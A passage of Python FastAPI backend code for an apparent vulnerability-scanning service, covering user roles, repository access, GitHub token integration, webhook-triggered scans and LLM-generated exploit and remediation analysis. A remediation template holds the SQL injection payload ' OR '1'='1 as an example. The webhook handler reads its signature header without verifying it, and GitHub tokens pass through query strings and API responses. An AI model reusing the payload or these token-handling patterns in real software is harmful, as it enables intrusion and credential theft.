            "assigned_repo_count": len(assigned_ids),
        })
    return result

@app.put("/api/admin/users/{user_id}/role")
def admin_change_role(
    user_id: int,
    body: ChangeRoleRequest,
    admin: User = Depends(require_admin),
    db: Session = Depends(get_db),
):
    target = db.query(User).filter(User.id == user_id).first()
    if not target:
        raise HTTPException(status_code=404, detail="User not found")
    if target.id == admin.id:
        raise HTTPException(status_code=400, detail="Cannot change your own role")
    try:
        new_role = UserRole(body.role.upper())
    except ValueError:
        raise HTTPException(status_code=400, detail=f"Invalid role: {body.role}")
    target.role = new_role
    db.commit()
    return {"ok": True, "user_id": user_id, "new_role": new_role.value}

@app.delete("/api/admin/users/{user_id}")
def admin_delete_user(
    user_id: int,
    admin: User = Depends(require_admin),
    db: Session = Depends(get_db),
):
    target = db.query(User).filter(User.id == user_id).first()
    if not target:
        raise HTTPException(status_code=404, detail="User not found")
    if target.id == admin.id:
        raise HTTPException(status_code=400, detail="Cannot delete yourself")
    db.delete(target)
    db.commit()
    return {"ok": True, "deleted_user_id": user_id}


# ── Project Assignment Endpoints ──────────────────────────────────────────

@app.get("/api/admin/users/{user_id}/repos")
def admin_get_user_repos(
    user_id: int,
    admin: User = Depends(require_admin),
    db: Session = Depends(get_db),
):
    """Get repos assigned to a specific user."""
    target = db.query(User).filter(User.id == user_id).first()
    if not target:
        raise HTTPException(status_code=404, detail="User not found")
    assigned = db.execute(
        user_repo_access.select().where(user_repo_access.c.user_id == user_id)
    ).fetchall()
    repo_ids = [r.repo_id for r in assigned]
    repos = db.query(Repository).filter(Repository.id.in_(repo_ids)).all() if repo_ids else []
    return {
        "user_id": user_id,
        "repos": [{"id": r.id, "name": r.name} for r in repos],
    }


class AssignReposRequest(BaseModel):
    repo_ids: List[int]


@app.put("/api/admin/users/{user_id}/repos")
def admin_assign_repos(
    user_id: int,
    body: AssignReposRequest,
    admin: User = Depends(require_admin),
    db: Session = Depends(get_db),
):
    """Assign repos to a user. Replaces existing assignments."""
    target = db.query(User).filter(User.id == user_id).first()
    if not target:
        raise HTTPException(status_code=404, detail="User not found")

    # Clear existing assignments
    db.execute(user_repo_access.delete().where(user_repo_access.c.user_id == user_id))

    # Insert new assignments
    for rid in body.repo_ids:
        repo = db.query(Repository).filter(Repository.id == rid).first()
        if repo:
            db.execute(user_repo_access.insert().values(user_id=user_id, repo_id=rid))
    db.commit()
    return {"ok": True, "user_id": user_id, "assigned_repo_ids": body.repo_ids}


# ── Helper: repos accessible to a user ────────────────────────────────────

def _user_accessible_repo_ids(user: User, db: Session) -> list:
    """Return list of repo IDs the user can access.
    ADMIN = all repos. DEVELOPER/VIEWER = only assigned repos."""
    if user.role == UserRole.ADMIN:
        return [r.id for r in db.query(Repository.id).all()]
    assigned = db.execute(
        user_repo_access.select().where(user_repo_access.c.user_id == user.id)
    ).fetchall()
    return [r.repo_id for r in assigned]


# ============================= SCANS LIST ==================================

@app.get("/api/scans")
def list_scans(
    limit: int = Query(100, ge=1, le=500),
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Return scans filtered by user access, with real severity data."""
    accessible_ids = _user_accessible_repo_ids(current_user, db)

    q = db.query(Scan).order_by(Scan.started_at.desc())
    # Non-admin users only see scans for their assigned repos
    if current_user.role != UserRole.ADMIN:
        q = q.filter(Scan.repo_id.in_(accessible_ids))
    scans = q.limit(limit).all()

    result = []
    for s in scans:
        repo = db.query(Repository).filter(Repository.id == s.repo_id).first()

        # Get real severity breakdown for this scan's findings (excluding FP >79%)
        scan_finding_ids = db.execute(
            scan_findings.select().where(scan_findings.c.scan_id == s.id)
        ).fetchall()
        fids = [r.finding_id for r in scan_finding_ids]

        severity_breakdown = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0, "INFO": 0}
        total_real = 0
        if fids:
            for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
                cnt = _fp_base_query(db).filter(
                    Finding.id.in_(fids),
                    Finding.severity == sev,
                ).count()
                severity_breakdown[sev] = cnt
                total_real += cnt

        result.append({
            "id": s.id,
            "repo": repo.name if repo else (s.scan_path or "Unknown"),
            "source": s.scan_source,
            "status": s.status,
            "started_at": s.started_at.isoformat() if s.started_at else None,
            "finished_at": s.finished_at.isoformat() if s.finished_at else None,
            "total_vulnerabilities": total_real,
            "severity": severity_breakdown,
            "meta": s.scan_meta,
        })
    return result


# ============================= REPOS LIST ==================================

@app.get("/api/repos")
def list_repos(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Return repositories filtered by user access, with accurate counts."""
    accessible_ids = _user_accessible_repo_ids(current_user, db)

    q = db.query(Repository).order_by(Repository.id.desc())
    if current_user.role != UserRole.ADMIN:
        q = q.filter(Repository.id.in_(accessible_ids))
    repos = q.all()

    result = []
    for r in repos:
        scan_count = db.query(Scan).filter(Scan.repo_id == r.id).count()
        # Only count OPEN findings, filtered by false-positive exclusion
        finding_count = _fp_base_query(db).filter(Finding.repo_id == r.id).count()
        result.append({
            "id": r.id,
            "name": r.name,
            "url": r.url,
            "platform": r.platform,
            "last_scan": r.last_scan.isoformat() if r.last_scan else None,
            "active": True,
            "scan_count": scan_count,
            "finding_count": finding_count,
        })
    return result


def require_actions_api_key(
    api_key: Optional[str] = Header(default=None, alias="X-OWASPGuard-Actions-Key"),
) -> None:
    expected = os.getenv("OWASPGUARD_ACTIONS_API_KEY", "")
    if not expected:
        raise HTTPException(status_code=503, detail="Actions repository integration is not configured")
    if not api_key or not hmac.compare_digest(api_key, expected):
        raise HTTPException(status_code=401, detail="Invalid Actions API key")


@app.get("/api/actions/repositories", dependencies=[Depends(require_actions_api_key)])
def actions_list_repositories(
    response: Response,
    db: Session = Depends(get_db),
):
    """Return active GitHub repository metadata for the scheduled Actions scanner."""
    response.headers["Cache-Control"] = "no-store"
    repos = (
        db.query(Repository)
        .filter(Repository.active.is_(True), Repository.platform == "github")
        .order_by(Repository.id)
        .all()
    )
    return [{"id": repo.id, "name": repo.name, "url": repo.url} for repo in repos]


@app.get(
    "/api/actions/repositories/{repo_id}",
    dependencies=[Depends(require_actions_api_key)],
)
def actions_get_repository(
    repo_id: int,
    response: Response,
    db: Session = Depends(get_db),
):
    """Return one repository's clone credential to its isolated Actions job."""
    response.headers["Cache-Control"] = "no-store"
    repo = (
        db.query(Repository)
        .filter(
            Repository.id == repo_id,
            Repository.active.is_(True),
            Repository.platform == "github",
        )
        .first()
    )
    if repo is None:
        raise HTTPException(status_code=404, detail="Active GitHub repository not found")
    return {
        "id": repo.id,
        "name": repo.name,
        "url": repo.url,
        "github_token": repo.github_token,
    }


@app.post("/api/repos")
def add_repo(
    body: dict,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_developer_or_admin),
):
    """Register a new repository."""
    raw_name = body.get("name", "").strip()
    if not raw_name:
        raise HTTPException(status_code=400, detail="Repository name required")

    # Accept full GitHub URLs as input — extract clean owner/repo name
    if "github.com" in raw_name:
        clean_url = _normalize_github_url(raw_name)
        # Extract owner/repo from the normalised URL
        path = clean_url.replace("https://github.com/", "").rstrip("/")
        if path.endswith(".git"):
            path = path[:-4]
        name = path  # e.g. "ADIR360/my-repo"
    else:
        name = raw_name

    if not name:
        raise HTTPException(status_code=400, detail="Could not parse a valid repo name from the input")

    existing = db.query(Repository).filter(Repository.name == name).first()
    if existing:
        raise HTTPException(status_code=409, detail="Repository already registered")

    # Always compute the canonical url from the clean name
    clean_url = _normalize_github_url(f"https://github.com/{name}")
    repo = Repository(
        name=name,
        url=clean_url,
        platform=body.get("platform", "github"),
    )
    db.add(repo)
    db.commit()
    db.refresh(repo)
    return {"id": repo.id, "name": repo.name, "url": repo.url, "platform": repo.platform}


# ============================= REPO URL REPAIR =============================

@app.post("/api/admin/repos/fix-urls")
def fix_repo_urls(
    admin: User = Depends(require_admin),
    db: Session = Depends(get_db),
):
    """One-shot admin endpoint: repair malformed repo name/url rows in the DB.

    Fixes repos whose name is a full URL (https://github.com/owner/repo) so
    that: name → owner/repo, url → https://github.com/owner/repo.git
    """
    repos = db.query(Repository).all()
    fixed = []
    skipped = []
    for r in repos:
        needs_fix = False
        new_name = r.name
        new_url = r.url

        # Fix name: if it contains github.com, extract owner/repo
        if r.name and "github.com" in r.name:
            norm = _normalize_github_url(r.name)
            path = norm.replace("https://github.com/", "").rstrip("/")
            if path.endswith(".git"):
                path = path[:-4]
            if path and "/" in path and ":" not in path:
                new_name = path
                needs_fix = True

        # Fix url: recompute canonical url from clean name
        candidate_url = _normalize_github_url(f"https://github.com/{new_name}")
        try:
            _p = candidate_url.replace("https://github.com/", "").rstrip(".git").strip("/")
            _o, _rn = _p.split("/", 1)
            if ":" not in _o and _o and _rn:
                if candidate_url != r.url:
                    new_url = candidate_url
                    needs_fix = True
        except ValueError:
            pass

        if needs_fix:
            log.info("[FixURLs] Repo #%d: name '%s' → '%s' | url '%s' → '%s'",
                     r.id, r.name, new_name, r.url, new_url)
            r.name = new_name
            r.url = new_url
            fixed.append({"id": r.id, "old_name": r.name, "new_name": new_name,
                           "old_url": r.url, "new_url": new_url})
        else:
            skipped.append(r.id)

    db.commit()
    return {
        "fixed": len(fixed),
        "skipped": len(skipped),
        "details": fixed,
    }


@app.post("/api/admin/findings/backfill-context")
def backfill_context_window(
    admin: User = Depends(require_admin),
    db: Session = Depends(get_db),
):
    """One-shot: populate context_window for all findings that are missing it.

    For findings where context_window is empty or too short, uses:
    1. Live file resolution (if the original file is still on disk — e.g. local scans)
    2. Falls back to code_snippet as a single-line placeholder

    Run this once after upgrading to get context for previously stored findings.
    """
    findings_missing = db.query(Finding).all()
    enriched = skipped = 0
    for f in findings_missing:
        has_ctx = bool(f.context_window and f.context_window.strip() and
                       len(f.context_window.strip().splitlines()) >= 3)
        if has_ctx:
            skipped += 1
            continue
        # Try live file enrichment
        live = _enrich_context_window(f.file_path or "", f.line_number or 0)
        if live.strip():
            f.context_window = live
            if not f.code_snippet or not f.code_snippet.strip():
                lines = live.splitlines()
                vuln_idx = min(10, len(lines) - 1)
                f.code_snippet = lines[vuln_idx] if lines else ""
            enriched += 1
        elif f.code_snippet and f.code_snippet.strip():
            # Fallback: use code_snippet as context_window (single line is better than nothing)
            if not f.context_window or not f.context_window.strip():
                f.context_window = f.code_snippet
            skipped += 1
        else:
            skipped += 1
    db.commit()
    return {"enriched": enriched, "skipped": skipped, "total": enriched + skipped}


# ============================= GITHUB INTEGRATION ===========================

class GitHubConnectRequest(BaseModel):
    github_token: str = Field(..., description="GitHub Personal Access Token")
    include_private: bool = Field(default=True)

class WebhookSetupRequest(BaseModel):
    repo_name: str = Field(..., description="Full repo name (owner/repo)")
    callback_url: str = Field(..., description="Webhook callback URL")


@app.post("/api/github/connect")
def github_connect(
    body: GitHubConnectRequest,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Connect a GitHub account — discovers all repos and registers them."""
    try:
        from core.github_integration import list_user_repos
        repos_data = list_user_repos(body.github_token, body.include_private)
    except ValueError as exc:
        raise HTTPException(status_code=401, detail=str(exc))
    except Exception as exc:
        raise HTTPException(status_code=500, detail=f"GitHub API error: {exc}")

    registered = []
    skipped = []
    for rd in repos_data:
        repo_name = rd["name"]
        existing = db.query(Repository).filter(Repository.name == repo_name).first()
        if existing:
            # Refresh or update the stored PAT for this repo whenever a new token is provided.
            if existing.github_token != body.github_token:
                existing.github_token = body.github_token
                db.commit()
            skipped.append(repo_name)
            continue

        repo = Repository(
            name=repo_name,
            url=rd["url"],
            platform="github",
            github_token=body.github_token,
            scan_interval=28800,  # 8 hours default
        )
        db.add(repo)
        registered.append(repo_name)

    db.commit()
    # Trigger background scan for all newly registered repos
    def _scan_new_repos():
        import time, tempfile as _tmp
        time.sleep(3)
        for rd in repos_data:
            if rd["name"] not in registered:
                continue
            temp_dir = _tmp.mkdtemp(prefix="owaspguard_connect_")
            try:
                repo_scan_db = next(get_db())
                existing_repo = repo_scan_db.query(Repository).filter(
                    Repository.name == rd["name"]
                ).first()
                if not existing_repo:
                    continue
                clone_url = _normalize_github_url(rd["url"])
                auth_url = _inject_token_into_url(clone_url, body.github_token)
                if GIT_AVAILABLE:
                    try:
                        git.Repo.clone_from(auth_url, temp_dir, depth=1)
                        results = run_scan_service(
                            project_path=temp_dir,
                            languages=["python", "javascript"],
                            max_workers=2,
                            use_online_cve=False,
                        )
                        safe = _make_json_safe(results)
                        _persist_scan_findings(
                            safe.get("findings", []), "github",
                            clone_url, safe.get("stats", {}), repo_scan_db
                        )
                        log.info("[GitHubConnect] Auto-scan complete for %s", rd["name"])
                    except Exception as exc:
                        log.warning("[GitHubConnect] Auto-scan failed for %s: %s", rd["name"], exc)
            finally:
                import shutil as _sh
                _sh.rmtree(temp_dir, ignore_errors=True)

    if registered:
        import threading
        threading.Thread(target=_scan_new_repos, daemon=True).start()

    return {
        "total_discovered": len(repos_data),
        "registered": len(registered),
        "skipped": len(skipped),
        "scan_triggered": len(registered) > 0,
        "repos": [{
            "name": rd["name"],
            "url": rd["url"],
            "private": rd["private"],
            "language": rd.get("language"),
            "status": "registered" if rd["name"] in registered else "already_exists",
        } for rd in repos_data],
    }


@app.get("/api/github/status")
def github_status(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Return current GitHub integration status for the user."""
    # Count repos that have a github_token (= were registered via GitHub integration)
    github_repos = db.query(Repository).filter(
        Repository.platform == "github",
        Repository.github_token.isnot(None),
        Repository.github_token != "",
    ).all()

    if not github_repos:
        return {"connected": False, "repo_count": 0, "repos": []}

    return {
        "connected": True,
        "repo_count": len(github_repos),
        "repos": [{"id": r.id, "name": r.name, "url": r.url} for r in github_repos],
    }


@app.delete("/api/github/disconnect")
def github_disconnect(
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """
    Fully disconnect GitHub integration.

    Removes ALL data associated with GitHub-connected repositories:
    - All findings (and scan_findings join rows)
    - All scans
    - All repositories that were connected via GitHub PAT
    No history remains anywhere.
    """
    github_repos = db.query(Repository).filter(
        Repository.platform == "github",
        Repository.github_token.isnot(None),
        Repository.github_token != "",
    ).all()

    if not github_repos:
        return {"ok": True, "message": "No GitHub integration found", "removed": {}}

    repo_ids = [r.id for r in github_repos]
    removed_counts = {"repos": 0, "scans": 0, "findings": 0}

    # 1. Get all scans for these repos
    scans = db.query(Scan).filter(Scan.repo_id.in_(repo_ids)).all()
    scan_ids = [s.id for s in scans]

    # 2. Delete scan_findings join rows
    if scan_ids:
        db.execute(scan_findings.delete().where(scan_findings.c.scan_id.in_(scan_ids)))

    # 3. Delete findings for these repos
    findings_deleted = db.query(Finding).filter(Finding.repo_id.in_(repo_ids)).delete(
        synchronize_session=False
    )
    removed_counts["findings"] = findings_deleted

    # 4. Delete scans
    scans_deleted = db.query(Scan).filter(Scan.repo_id.in_(repo_ids)).delete(
        synchronize_session=False
    )
    removed_counts["scans"] = scans_deleted

    # 5. Remove user_repo_access entries
    db.execute(user_repo_access.delete().where(user_repo_access.c.repo_id.in_(repo_ids)))

    # 6. Delete the repositories themselves
    repos_deleted = db.query(Repository).filter(Repository.id.in_(repo_ids)).delete(
        synchronize_session=False
    )
    removed_counts["repos"] = repos_deleted

    db.commit()
    log.info("[GitHubDisconnect] Removed %s", removed_counts)

    return {
        "ok": True,
        "message": "GitHub integration disconnected. All history permanently deleted.",
        "removed": removed_counts,
    }


@app.get("/api/github/repos")
def github_list_repos(
    token: str = Query(..., description="GitHub PAT"),
    current_user: User = Depends(get_current_user),
):
    """Preview repos available with a GitHub token (without registering)."""
    try:
        from core.github_integration import list_user_repos
        return list_user_repos(token)
    except ValueError as exc:
        raise HTTPException(status_code=401, detail=str(exc))


# ============================= WEBHOOKS =====================================

@app.post("/api/webhooks/github")
async def github_webhook(
    request_obj: dict,
    background_tasks: BackgroundTasks,
    x_github_event: Optional[str] = Header(default=None, alias="X-GitHub-Event"),
    x_hub_signature_256: Optional[str] = Header(default=None, alias="X-Hub-Signature-256"),
):
    """Receive GitHub webhook events and trigger scans."""
    event_type = x_github_event or "unknown"
    log.info("[Webhook] Received event: %s", event_type)

    # Extract repo info from payload
    repo_data = request_obj.get("repository", {})
    repo_full_name = repo_data.get("full_name", "")
    clone_url = repo_data.get("clone_url", "")

    if not repo_full_name:
        raise HTTPException(status_code=400, detail="Missing repository info in webhook payload")

    # Determine the branch to scan
    branch = None
    trigger_type = event_type

    if event_type == "push":
        ref = request_obj.get("ref", "")
        if ref.startswith("refs/heads/"):
            branch = ref.replace("refs/heads/", "")
        trigger_type = "push"

    elif event_type == "pull_request":
        pr = request_obj.get("pull_request", {})
        action = request_obj.get("action", "")
        if action in ("opened", "synchronize", "reopened"):
            branch = pr.get("head", {}).get("ref", None)
            trigger_type = f"pr_{action}"
        else:
            return {"status": "skipped", "reason": f"PR action '{action}' does not trigger scan"}

    elif event_type in ("merge_group", "check_suite"):
        branch = request_obj.get("merge_group", {}).get("head_ref")
        trigger_type = "merge"

    else:
        return {"status": "skipped", "reason": f"Event '{event_type}' not configured for scanning"}

    # Find or create the repo in the DB
    db = next(get_db())
    repo = db.query(Repository).filter(Repository.name == repo_full_name).first()
    token = repo.github_token if repo else None

    if not repo:
        repo = Repository(name=repo_full_name, url=clone_url, platform="github")
        db.add(repo)
        db.commit()
        db.refresh(repo)

    # Trigger background scan
    def _webhook_scan():
        import time
        time.sleep(2)  # small delay
        temp_dir = tempfile.mkdtemp(prefix="owaspguard_webhook_")
        try:
            if not GIT_AVAILABLE:
                log.warning("[Webhook] GitPython not available")
                return

            scan_url = _normalize_github_url(clone_url)
            auth_url = _inject_token_into_url(scan_url, token) if token else scan_url

            clone_opts = {"url": auth_url, "to_path": temp_dir, "depth": 1}
            if branch:
                clone_opts["branch"] = branch

            try:
                git.Repo.clone_from(**clone_opts)
            except Exception as exc:
                log.warning("[Webhook] Clone failed: %s", exc)
                return

            results = run_scan_service(
                project_path=temp_dir,
                languages=["python", "javascript"],
                max_workers=4,
                use_online_cve=True,
            )
            safe = _make_json_safe(results)
            safe_stats = safe.get("stats", {})
            safe_stats["trigger"] = trigger_type
            safe_stats["branch"] = branch or "default"
            safe_stats["webhook"] = True

            try:
                scan_db = next(get_db())
                _persist_scan_findings(
                    safe.get("findings", []), "github", scan_url, safe_stats, scan_db
                )
                log.info("[Webhook] Scan complete for %s/%s (%s) — %d findings",
                         repo_full_name, branch, trigger_type, len(safe.get("findings", [])))
            except Exception as exc:
                log.warning("[Webhook] Persist failed: %s", exc)
        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)

    background_tasks.add_task(_webhook_scan)

    return {
        "status": "scan_triggered",
        "repo": repo_full_name,
        "branch": branch,
        "trigger": trigger_type,
    }


# ============================= EXPLOITABILITY ENGINE ========================

@app.post("/api/vulnerabilities/{vuln_id}/exploit-analysis")
def run_exploit_analysis(
    vuln_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Run the exploitability engine on a specific finding."""
    finding = db.query(Finding).filter(Finding.id == vuln_id).first()
    if not finding:
        raise HTTPException(status_code=404, detail="Vulnerability not found")

    # Convert to dict for the engine
    finding_dict = _finding_to_dict(finding)

    # If the repository has a private GitHub PAT for cloning/fetching, also
    # reuse it as the Haiku/VS Code token source for LLM access.
    if finding.repo_id:
        repo = db.query(Repository).filter(Repository.id == finding.repo_id).first()
        if repo and repo.github_token:
            finding_dict["_github_token"] = repo.github_token

    try:
        from core.exploitability_engine import analyze_exploitability, run_exploit_verification

        # Step 1: Generate exploit analysis
        analysis = analyze_exploitability(finding_dict, use_llm=True)

        # Step 2: Verify through AI SAST
        analysis = run_exploit_verification(finding_dict, analysis)

        # Step 3: Persist results — exploit_confirmed ONLY if the full
        # pipeline (exploit analysis + SAST verification + reconciliation)
        # concluded TRUE_POSITIVE. Never bypass SAST verification.
        finding.exploit_analysis = _make_json_safe(analysis)
        final = analysis.get("final_verdict", "UNCERTAIN")
        finding.exploit_confirmed = final == "TRUE_POSITIVE"
        db.commit()

        return {
            "vuln_id": vuln_id,
            "analysis": _make_json_safe(analysis),
            "exploit_confirmed": finding.exploit_confirmed,
        }
    except Exception as exc:
        log.exception("[ExploitEngine] Analysis failed for finding %d", vuln_id)
        raise HTTPException(status_code=500, detail=f"Exploit analysis failed: {exc}")


@app.get("/api/vulnerabilities/{vuln_id}/exploit-analysis")
def get_exploit_analysis(
    vuln_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Get the existing exploit analysis for a finding."""
    finding = db.query(Finding).filter(Finding.id == vuln_id).first()
    if not finding:
        raise HTTPException(status_code=404, detail="Vulnerability not found")

    return {
        "vuln_id": vuln_id,
        "analysis": finding.exploit_analysis,
        "exploit_confirmed": finding.exploit_confirmed,
        "has_analysis": finding.exploit_analysis is not None,
    }


# ───────────────────────────── DEEP CONTEXT ENGINE ──────────────────────────

@app.get("/api/vulnerabilities/{vuln_id}/deep-analyze")
async def deep_analyze_stream(
    vuln_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """
    Stream deep-context exploitability analysis via Server-Sent Events.

    Each SSE event is a JSON step object produced by DeepContextEngine.analyze().
    The engine runs in a background thread so long LLM calls (Ollama) do not
    block and steps are flushed to the client in real time.
    """
    finding = db.query(Finding).filter(Finding.id == vuln_id).first()
    if not finding:
        raise HTTPException(status_code=404, detail="Vulnerability not found")

    finding_dict = _finding_to_dict(finding)

    # ── Resolve project root & GitHub context ────────────────────────────────
    # For GitHub scans the temp clone dir is gone after scan completes, so:
    # Priority:
    #   1. Walk up from file_path (works if it's still an absolute local path)
    #   2. Use scan_path if it's a real dir that still exists
    #   3. Inject github_repo + github_token so engine fetches via GitHub API
    project_root: Optional[str] = None

    fp = finding.file_path or ""
    if fp and Path(fp).is_absolute():
        p = Path(fp)
        ancestors = [p.parent, p.parent.parent, p.parent.parent.parent,
                     p.parent.parent.parent.parent]
        for parent in ancestors:
            if parent.exists() and parent.is_dir():
                if (parent / ".git").exists():
                    project_root = str(parent)
                    break
                if project_root is None:
                    project_root = str(parent)

    # 2. Last scan with a real local dir
    if not project_root or not Path(project_root).exists():
        try:
            last_scan = (
                db.query(Scan)
                .filter(Scan.repo_id == finding.repo_id)
                .order_by(Scan.started_at.desc())
                .first()
            )
            if last_scan and last_scan.scan_path:
                sp = Path(last_scan.scan_path)
                if sp.exists() and sp.is_dir():
                    project_root = str(sp)
                    log.info("[DeepAnalyze] Using scan_path as project root: %s", project_root)
        except Exception:
            pass

    # 3. GitHub repo context — inject repo slug + token so the engine can
    #    fetch files directly via GitHub raw API when no local copy exists
    repo = db.query(Repository).filter(Repository.id == finding.repo_id).first()
    github_repo_slug = None
    github_token_val = None
    if repo and repo.platform in ("github", "GitHub"):
        # Extract owner/repo from the URL or name
        import re as _re
        m = _re.search(r"github\.com[:/]([^/]+/[^/]+?)(?:\.git)?$", repo.url or repo.name or "")
        if not m:
            # name is already "owner/repo" format
            slug = (repo.name or "").strip("/")
            if "/" in slug and not slug.startswith("http"):
                github_repo_slug = slug
        else:
            github_repo_slug = m.group(1)

    # Fetch stored GitHub PAT for this user, repo access, or integration access.
    if github_repo_slug:
        # Repo-level token is the highest priority for this repo scan.
        if repo and repo.github_token:
            github_token_val = repo.github_token
        else:
            try:
                from OWASPGuard.api.db import GitHubIntegration
                gh_int = db.query(GitHubIntegration).first()
                if gh_int and gh_int.access_token:
                    github_token_val = gh_int.access_token
            except Exception:
                pass

    # Inject into finding_dict so engine can use GitHub API
    if github_repo_slug:
        finding_dict["_github_repo"] = github_repo_slug
        finding_dict["_github_token"] = github_token_val
        finding_dict["_github_branch"] = "main"  # engine will try HEAD if 404

    log.info("[DeepAnalyze] vuln=%d project_root=%s github_repo=%s",
             vuln_id, project_root, github_repo_slug)

    # ── Async streaming generator ────────────────────────────────────────────
    import asyncio, queue as _queue, threading

    SENTINEL = object()

    async def _stream():
        q: _queue.Queue = _queue.Queue()

        def _run_engine():
            """Run the synchronous engine in a background thread."""
            try:
                from core.deep_context_engine import DeepContextEngine
                engine = DeepContextEngine()
                for step in engine.analyze(finding_dict, project_root=project_root):
                    q.put(step)
            except Exception as exc:
                log.exception("[DeepAnalyze] Engine error for finding %d", vuln_id)
                q.put({
                    "type": "error", "target": "", "content": "",
                    "summary": f"Engine error: {exc}",
                    "stats": {"files": 0, "searches": 0},
                })
            finally:
                q.put(SENTINEL)

        thread = threading.Thread(target=_run_engine, daemon=True)
        thread.start()

        loop = asyncio.get_event_loop()

        while True:
            # Poll the queue without blocking the event loop
            try:
                item = await loop.run_in_executor(None, lambda: q.get(timeout=60))
            except Exception:
                break
            if item is SENTINEL:
                yield 'data: {"type": "done"}\n\n'
                break
            payload = json.dumps(_make_json_safe(item))
            yield f"data: {payload}\n\n"

    return StreamingResponse(
        _stream(),
        media_type="text/event-stream",
        headers={
            "Cache-Control":     "no-cache",
            "X-Accel-Buffering": "no",
        },
    )

# ============================= REMEDIATION ENGINE ===========================

@app.get("/api/vulnerabilities/{vuln_id}/remediation-stream")
async def remediation_stream(
    vuln_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """
    Stream AI-generated remediation guide via SSE.

    Calls Ollama to produce:
    - Root cause analysis
    - Vulnerable code (bad example, extracted from context_window)
    - Fixed code (good example with inline comments)
    - Step-by-step fix instructions
    - OWASP / CWE references
    """
    finding = db.query(Finding).filter(Finding.id == vuln_id).first()
    if not finding:
        raise HTTPException(status_code=404, detail="Vulnerability not found")

    fd = _finding_to_dict(finding)
    vuln_type  = fd.get("vuln_type") or "unknown"
    severity   = fd.get("severity") or "MEDIUM"
    owasp      = fd.get("owasp_category") or ""
    cwe        = fd.get("cwe_id") or ""
    file_path  = fd.get("file_path") or ""
    line_no    = fd.get("line_number") or 0
    description= fd.get("description") or ""
    code_ctx   = (fd.get("context_window") or fd.get("code_snippet") or "")[:3000]
    existing_remediation = fd.get("remediation") or ""
    existing_fix         = fd.get("secure_fix") or ""

    # Detect language from file extension
    ext = (file_path.rsplit(".", 1)[-1] if "." in file_path else "python").lower()
    lang_map = {
        "py": "Python", "js": "JavaScript", "ts": "TypeScript",
        "jsx": "JavaScript (React)", "tsx": "TypeScript (React)",
        "java": "Java", "go": "Go", "rb": "Ruby", "php": "PHP",
        "cs": "C#", "cpp": "C++", "c": "C", "rs": "Rust",
    }
    language = lang_map.get(ext, ext.title() or "Python")

    prompt = f"""You are a security engineer. Respond with ONLY a JSON object — no prose, no markdown fences.

Vulnerability: {vuln_type} | {severity} | {owasp} | {cwe}
Language: {language}
File: {file_path}:{line_no}
Description: {description}

Vulnerable code:
```
{code_ctx[:1500]}
```

Return this exact JSON structure:
{{
  "root_cause": "2-3 sentences why this vulnerability exists",
  "attack_scenario": "One concrete attacker scenario sentence",
  "vulnerable_code": "The exact bad code (3-8 lines)",
  "fixed_code": "The corrected code with inline comments (3-12 lines)",
  "step_by_step": ["Step 1", "Step 2", "Step 3"],
  "do_not": ["Anti-pattern 1", "Anti-pattern 2"],
  "severity_rationale": "One sentence why this severity is accurate"
}}"""

    import asyncio, queue as _queue, threading

    SENTINEL = object()

    async def _stream():
        q: _queue.Queue = _queue.Queue()

        def _call_ollama():
            # Fast path: check if ollama package + daemon are available before blocking
            ollama_ok = False
            try:
                import ollama as _ol
                _ol.list()   # instant check — fails fast if daemon is down
                ollama_ok = True
            except Exception:
                pass

            if not ollama_ok:
                q.put({"type": "fallback", "data": _builtin_remediation(fd)})
                q.put(SENTINEL)
                return

            try:
                import ollama as _ol
                response = _ol.chat(
                    model="phi3:mini",
                    messages=[{"role": "user", "content": prompt}],
                    stream=False,
                    options={"temperature": 0.05, "num_predict": 800},
                )
                raw = response.get("message", {}).get("content", "").strip()

                # Extract JSON from response
                import re as _re
                m = _re.search(r'\{[\s\S]*\}', raw)
                if m:
                    try:
                        data = json.loads(m.group(0))
                        q.put({"type": "result", "data": data})
                        # Cache on finding
                        try:
                            db2 = next(get_db())
                            f2 = db2.query(Finding).filter(Finding.id == vuln_id).first()
                            if f2:
                                if not f2.remediation and data.get("root_cause"):
                                    f2.remediation = data["root_cause"]
                                if not f2.secure_fix and data.get("fixed_code"):
                                    f2.secure_fix = data["fixed_code"]
                                db2.commit()
                        except Exception:
                            pass
                        return
                    except json.JSONDecodeError:
                        pass
                # Raw text fallback
                if raw:
                    q.put({"type": "raw", "data": raw})
                else:
                    q.put({"type": "fallback", "data": _builtin_remediation(fd)})

            except Exception as exc:
                log.warning("[Remediation] Ollama error: %s", exc)
                q.put({"type": "fallback", "data": _builtin_remediation(fd)})
            finally:
                q.put(SENTINEL)

        # Send "thinking" event immediately
        yield f'data: {json.dumps({"type": "thinking"})}\n\n'

        thread = threading.Thread(target=_call_ollama, daemon=True)
        thread.start()

        loop = asyncio.get_event_loop()
        while True:
            try:
                item = await loop.run_in_executor(None, lambda: q.get(timeout=50))
            except Exception:
                # Timeout — serve fallback so user never waits >50s
                yield f'data: {json.dumps({"type": "fallback", "data": _builtin_remediation(fd)})}\n\n'
                break
            if item is SENTINEL:
                yield f'data: {json.dumps({"type": "done"})}\n\n'
                break
            yield f"data: {json.dumps(item)}\n\n"

    return StreamingResponse(
        _stream(),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"},
    )


def _builtin_remediation(fd: dict) -> dict:
    """Built-in remediation templates when Ollama is unavailable."""
    vt = (fd.get("vuln_type") or "").lower()
    owasp = fd.get("owasp_category") or ""
    cwe   = fd.get("cwe_id") or ""

    templates = {
        "sql_injection": {
            "root_cause": "User-controlled data is concatenated directly into SQL queries without sanitization, allowing attackers to alter query logic.",
            "attack_scenario": "An attacker provides ' OR '1'='1 as input, bypassing authentication or extracting all rows.",
